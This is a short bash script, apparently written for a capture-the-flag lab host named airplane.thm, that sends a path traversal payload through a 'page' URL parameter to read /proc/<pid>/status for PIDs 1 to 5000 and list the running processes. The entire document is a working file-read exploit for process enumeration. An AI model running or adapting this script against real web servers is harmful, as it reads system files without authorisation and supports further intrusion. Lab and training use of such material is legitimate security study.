#!/bin/bash

BASE_URL="http://airplane.thm:8000/?page="

for pid in $(seq 1 5000); do

    TARGET="../../../..//proc/$pid/status"

    RESP=$(curl -s --max-time 1 "${BASE_URL}${TARGET}")

    if echo "$RESP" | grep -q "Name:"; then
        NAME=$(echo "$RESP" | grep "Name:" | head -n1 | awk '{print $2}')
        STATE=$(echo "$RESP" | grep "State:" | head -n1 | cut -d':' -f2)

        echo "[+] PID $pid -> $NAME $STATE"
    fi

done
